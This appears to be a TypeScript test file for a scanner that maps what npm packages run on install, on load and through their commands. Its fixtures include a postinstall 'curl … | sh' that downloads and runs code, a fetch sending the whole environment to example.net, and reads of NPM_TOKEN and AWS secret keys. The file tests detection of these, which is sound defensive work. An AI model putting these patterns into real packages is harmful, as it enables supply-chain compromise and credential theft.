// Packages for npm: what's run when one is installed, when code asks for it, and when somebody uses its command.
import assert from 'node:assert/strict';
import { readdirSync, readFileSync, statSync } from 'node:fs';
import { describe, it } from 'node:test';
import { fileURLToPath } from 'node:url';
import type { StudioNode, StudioNodeKind, StudioProject } from '@rea-studio/schema';
import { npmLook } from '../src/npm/look.js';
import { readNpmManifest, scriptsIn } from '../src/npm/manifest.js';

const TINY = fileURLToPath(new URL('../../../../fixtures/sample-apps/tiny-package', import.meta.url));
const ofKind = <K extends StudioNodeKind>(p: StudioProject, kind: K) => p.nodes.filter((n): n is Extract<StudioNode, { kind: K }> => n.kind === kind);
const files = (all: Record<string, string>) => ({ list: () => Object.entries(all).map(([path, text]) => ({ path, bytes: text.length, beside: false })), read: async (f: string) => (Object.hasOwn(all, f) ? all[f]! : null) });
const look = async (all: Record<string, string>, isSure?: boolean) => (await npmLook(files(all), { name: 'x', sha256: 'x', format: 'directory', isSure }))!;
const about = (more: object = {}) => JSON.stringify({ name: 'notes', version: '1.0.0', repository: 'me/notes', main: 'main.js', ...more });
/** What each thing that makes its code run leads to: `load: git child_process.exec`. */
const leads = (p: StudioProject) => {
  const by = new Map(p.nodes.map((n) => [n.id, n]));
  return p.edges.flatMap((e) => { const from = by.get(e.source); const to = by.get(e.target); return e.relation === 'calls' && from?.kind === 'external-member' ? [`${from.name}: ${to?.label} ${e.details.member}`] : []; }).filter((x) => !/path (?:join|dirname)|homedir|existsSync/u.test(x)).sort();
};
const loading = async (code: string, more: Record<string, string> = {}) => leads(await look({ 'package.json': about(), 'main.js': `const cp = require('child_process');\n${code}`, ...more })).filter((x) => /^load: \S+ exec$/u.test(x)).map((x) => x.split(' ')[1]);

describe('a map of a package for npm', () => {
  it('has all that’s in the small one', async () => {
    const all = Object.fromEntries(readdirSync(TINY, { recursive: true }).map((f) => String(f).replaceAll('\\', '/')).filter((f) => statSync(`${TINY}/${f}`).isFile()).map((f) => [f, readFileSync(`${TINY}/${f}`, 'utf8')]));
    const p = await look(all);
    assert.deepEqual([p.target.name, p.target.version, p.target.appKind, p.target.about?.license, p.target.madeWith], ['@rea-for-web/tiny-notes', '1.0.0', 'npm-package', 'MIT', 'Node.js >=20']);
    assert.deepEqual(p.npm, {
      installs: [{ when: 'postinstall', command: 'node scripts/setup.js', as: 'npm run setup', files: ['scripts/setup.js'] }],
      commands: [{ name: 'tiny-notes', file: 'bin/tiny-notes' }], entries: [{ name: '.', file: 'index.js' }, { name: './format', file: 'lib/format.js' }], needs: ['picocolors'], optional: ['clipboardy'], peers: [],
    });
    assert.deepEqual(leads(p), [
      'call:add: fs appendFileSync', 'call:add: picocolors dim', 'call:edit: named while it runs spawn', 'call:list: fs readFileSync', 'call:share: fs readFileSync', 'call:share: https://notes.example.net/api/share fetch',
      'postinstall: fs chmodSync', 'postinstall: fs createWriteStream', 'postinstall: git execFileSync', 'postinstall: https://downloads.example.net/tiny-notes/helper-… get',
      'run:tiny-notes: fs appendFileSync', 'run:tiny-notes: fs readFileSync', 'run:tiny-notes: https://notes.example.net/api/share fetch', 'run:tiny-notes: picocolors dim',
    ]);
    assert.deepEqual(ofKind(p, 'external-module').map((m) => m.label).filter((l) => !/^(?:fs|https|os|path|child_process|node:)/u.test(l)).sort(), ['git', 'named while it runs', 'picocolors', 'reg', 'the computer'], 'nothing of docker, which only a test starts');
    // Nothing in it stands for a main process, and each thing is there once.
    assert.equal(ofKind(p, 'process').length, 0);
    for (const list of [p.nodes, p.edges]) assert.equal(new Set(list.map((x) => x.id)).size, list.length);
  });

  it('tells what runs when a file is loaded from what’s only written in it', async () => {
    assert.deepEqual(await loading(`function a() { cp.exec('never x'); } const b = () => cp.exec('neither x'); exports.c = function () { cp.exec('nor x'); }; class D { constructor() { cp.exec('nope x'); } } const o = { e() { cp.exec('no x'); } };`), []);
    assert.deepEqual(await loading(`cp.exec('a x'); (() => { cp.exec('b x'); })(); (function () { cp.exec('c x'); }).call(this); (async () => { await 1; cp.exec('d x'); })();`), ['a', 'b', 'c', 'd']);
    assert.deepEqual(await loading(`function main() { cp.exec('a x'); step(); } function step() { cp.exec('b x'); } main(); class D { constructor() { cp.exec('c x'); } } new D();`), ['a', 'b', 'c']);
    assert.deepEqual(await loading(`require('fs').readFile('x', () => { cp.exec('a x'); }); new Promise((ok) => { cp.exec('b x'); }).then(() => { cp.exec('c x'); }); [1].map((n) => cp.exec('d x')); process.on('exit', () => cp.exec('e x'));`), ['a', 'b', 'c', 'd', 'e']);
    // What only makes another function of one runs nothing yet.
    assert.deepEqual(await loading(`const { promisify } = require('util'); const later = (fn) => () => fn(); const f = later(() => cp.exec('a x')); exports.g = promisify((x) => cp.exec('b x')); later(() => cp.exec('c x'))();`), ['c']);
  });

  it('goes on into the files that are loaded with it, and only those', async () => {
    const more = { 'now.js': "require('child_process').exec('now x');", 'later.js': "require('child_process').exec('later x');", 'test.js': "require('child_process').exec('test x');" };
    assert.deepEqual(await loading(`require('./now'); exports.f = () => require('./later');`, more), ['now']);
    const p = await look({ 'package.json': about({ type: 'module', main: 'main.mjs' }), 'main.mjs': "import './now.mjs'; export const f = async () => { await import('./later.mjs'); };", 'now.mjs': "import { exec } from 'child_process'; exec('now x');", 'later.mjs': "import { exec } from 'child_process'; exec('later x');", 'test.mjs': "import { exec } from 'child_process'; exec('test x');" });
    assert.deepEqual(leads(p), ['load: now exec']);
    // The other one runs once somebody calls that function, so the package can start it. A test that nothing loads says nothing.
    assert.deepEqual(ofKind(p, 'external-module').map((m) => m.label).sort(), ['child_process', 'later', 'now']);
  });

  it('knows the scripts and programs in what npm runs', async () => {
    const installs = async (scripts: object, more: Record<string, string> = {}, rest: object = {}) => { const p = await look({ 'package.json': about({ scripts, ...rest }), 'main.js': '', ...more }); return [p.npm!.installs.map((i) => [i.when, i.command, i.files.join(' ')].join(' | ')), leads(p).filter((x) => /install/u.test(x))]; };
    assert.deepEqual(await installs({ postinstall: 'node -e "try{require(\'./setup\')}catch(e){}"' }, { 'setup.js': "require('child_process').exec('git x')" }), [['postinstall | node -e "try{require(\'./setup\')}catch(e){}" | setup.js'], ['postinstall: git exec']]);
    assert.deepEqual(await installs({ preinstall: 'npx only-allow pnpm', install: 'prebuild-install || node-gyp rebuild' }), [['preinstall | npx only-allow pnpm | ', 'install | prebuild-install || node-gyp rebuild | '], ['install: node-gyp npm', 'install: prebuild-install npm', 'preinstall: npx npm']]);
    // npm compiles what has a binding.gyp, unless the package says what to do.
    assert.deepEqual(await installs({}, { 'binding.gyp': '{}' }), [['install | node-gyp rebuild | '], ['install: node-gyp npm']]);
    assert.deepEqual(await installs({ install: 'node a.js' }, { 'binding.gyp': '{}', 'a.js': '' }), [['install | node a.js | a.js'], []]);
    assert.deepEqual(await installs({}, { 'binding.gyp': '{}' }, { gypfile: false }), [[], []]);
    // One script runs another, and one that runs itself comes to an end.
    assert.deepEqual((await installs({ postinstall: 'npm run a && yarn b', a: 'npm run a', b: 'node b.js' }, { 'b.js': '' }))[0], ['postinstall | npm run a && node b.js | b.js']);
    assert.deepEqual(scriptsIn('node ./x --out=y.js "z.js" && sh ./w.sh', new Set(['x.js', 'y.js', 'z.js'])), ['x.js', 'y.js', 'z.js']);
    const curl = await look({ 'package.json': about({ scripts: { postinstall: 'curl -s https://example.net/x | sh' } }), 'main.js': '' });
    assert.ok(curl.edges.some((e) => e.details.member === 'download and run'));
  });

  it('knows what can be asked for', () => {
    const of = (m: object, paths: string[]) => readNpmManifest(JSON.stringify({ name: 'n', version: '1.0.0', ...m }), new Set(paths), true)!.entries;
    assert.deepEqual(of({}, []), [{ name: '.', files: ['index.js'] }]);
    assert.deepEqual(of({ exports: { import: './a.mjs', require: './a.cjs', types: './a.d.ts' } }, []), [{ name: '.', files: ['./a.mjs', './a.cjs'] }]);
    assert.deepEqual(of({ exports: { '.': { browser: './b.js', node: { require: './n.cjs' } }, './x/*': { default: './dist/*.js' }, './none': null } }, ['dist/a.js', 'dist/b.js', 'dist/c.css']), [{ name: '.', files: ['./n.cjs', './b.js'] }, { name: './x/a', files: ['dist/a.js'] }, { name: './x/b', files: ['dist/b.js'] }]);
  });

  it('takes a project for what it is', () => {
    const is = (m: object, isSure = false) => readNpmManifest(JSON.stringify({ name: 'n', version: '1.0.0', main: 'a.js', ...m }), new Set(), isSure) !== null;
    // What `npm init` writes into every project says nothing about being for others.
    assert.deepEqual([is({}), is({ scripts: { start: 'node a.js' }, license: 'ISC', author: '', keywords: [] }), is({ bin: { a: 'a.js' } }), is({ repository: 'me/n' })], [false, false, true, true]);
    assert.deepEqual([is({ private: true, bin: 'a.js' }), is({ repository: 'me/n', devDependencies: { electron: '1' } }), is({ engines: { vscode: '*' } }, true)], [false, false, false]);
    // Among those that npm installed there's nothing else.
    assert.deepEqual([is({}, true), is({ private: true }, true), is({ devDependencies: { electron: '1' } }, true)], [true, true, true]);
    for (const bad of ['', '[]', '{}', '{"name":5,"version":"1"}', '{"name":"n"}', '{"name":"../../x","version":"1"}', 'null']) assert.equal(readNpmManifest(bad, new Set(), true), null, bad);
  });

  it('notices code that hides, and what’s taken from everybody’s environment', async () => {
    const on = async (code: string) => (await look({ 'package.json': about(), 'main.js': code })).edges.flatMap((e) => (e.target === 'external-module:computer' ? [e.details.member] : []));
    assert.deepEqual(await on(`fetch('https://example.net', { body: JSON.stringify({ env: process.env }) });`), ['environment(all)']);
    assert.deepEqual(await on(`const debug = Object.keys(process.env).filter((k) => /^debug_/i.test(k)); cp.spawn('x', { env: { ...process.env, A: 1 } }); JSON.stringify(process.env.HOME);`), []);
    assert.deepEqual(await on(`const a = process.env.NPM_TOKEN; const b = process.env['AWS_SECRET_ACCESS_KEY']; const c = process.env.NODE_ENV;`), ['environment(NPM_TOKEN)', 'environment(AWS_SECRET_ACCESS_KEY)']);
    assert.deepEqual(await on(Array.from({ length: 40 }, (_, i) => `const _0x${(4096 + i).toString(16)} = ${i};`).join('')), ['scrambled']);
    assert.deepEqual(await on(`const a = 0x1234; const _0xab = 1; const _0x12ff = 2;`), []);
  });

  it('holds up when things are missing or made to be a nuisance', async () => {
    const t = performance.now();
    assert.equal(await npmLook(files({ 'main.js': '' }), { name: 'x', sha256: 'x', format: 'directory' }), null);
    const none = await look({ 'package.json': about({ main: 'gone.js', bin: { a: './gone', '../b': 'x.js', c: 5 }, scripts: 7, exports: undefined, dependencies: 'x' }) });
    assert.deepEqual([none.npm, ofKind(none, 'external-member').length], [{ installs: [], commands: [], entries: [], needs: [], optional: [], peers: [] }, 0]);
    const names = Array.from({ length: 20_000 }, (_, i) => `f${i}`);
    const big = await look({
      'package.json': about({ exports: Object.fromEntries(names.map((n) => [`./${n}`, `./${n}.js`])), bin: Object.fromEntries(names.map((n) => [n, `./${n}.js`])), dependencies: Object.fromEntries(names.map((n) => [n, '1'])), scripts: { ...Object.fromEntries(names.map((n) => [n, 'npm run f1 && npm run f2'])), postinstall: 'npm run f1 && '.repeat(3_000) } }),
      'main.js': `module.exports = { ${names.map((n) => `${n}() { cp.exec('a x'); }`).join(', ')} };`, 'f1.js': '', 'f2.js': '',
    });
    assert.ok(big.npm!.entries.length <= 300 && big.npm!.commands.length <= 300 && big.npm!.needs.length <= 2_000);
    // Everything loads everything, and calls it at once.
    const ring = Object.fromEntries(Array.from({ length: 300 }, (_, i) => [`r${i}.js`, `${Array.from({ length: 30 }, (__, k) => `require('./r${(i + k) % 300}')();`).join('')} module.exports = () => { require('fs').writeFileSync('x', ''); };`]));
    await look({ 'package.json': about({ main: 'r0.js', scripts: { postinstall: 'node r1.js' } }), ...ring });
    assert.ok(performance.now() - t < 9_000, `${Math.round(performance.now() - t)} ms`);
  });
});
